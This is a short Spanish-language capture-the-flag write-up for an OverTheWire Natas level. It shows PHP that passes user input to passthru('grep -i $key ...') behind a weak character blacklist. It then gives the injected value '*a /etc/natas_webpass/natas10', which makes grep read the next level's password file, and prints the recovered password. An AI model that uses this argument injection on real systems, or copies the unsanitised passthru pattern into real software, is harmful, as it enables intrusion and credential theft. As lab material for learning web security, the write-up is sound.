Ahora tenemos un caso similar al de antes pero con una validacion de por medio 
`$key = "";      if(array_key_exists("needle", $_REQUEST)) {    $key = $_REQUEST["needle"];   }      if($key != "") {       if(preg_match('/[;|&]/',$key)) {           print "Input contains an illegal character!";       } else {        passthru("grep -i $key dictionary.txt");       }   }   ?>   </pre>`

Vemos que si el input contiene ; & o | nos dice que son caracteres invalidos, pero esto lo podemos bypassear simplemente poniendo 
*a /etc/natas_webpass/natas10 

esto va a printear todo lo que contenga a dentro de /etc/natas_webpass/natas10 y de dictionary.txt
![[Pasted image 20241015205800.png]]

con esto obtenemos 
UJdqkK1pTu6VLt9UHWAgRZz6sVUZ3lEk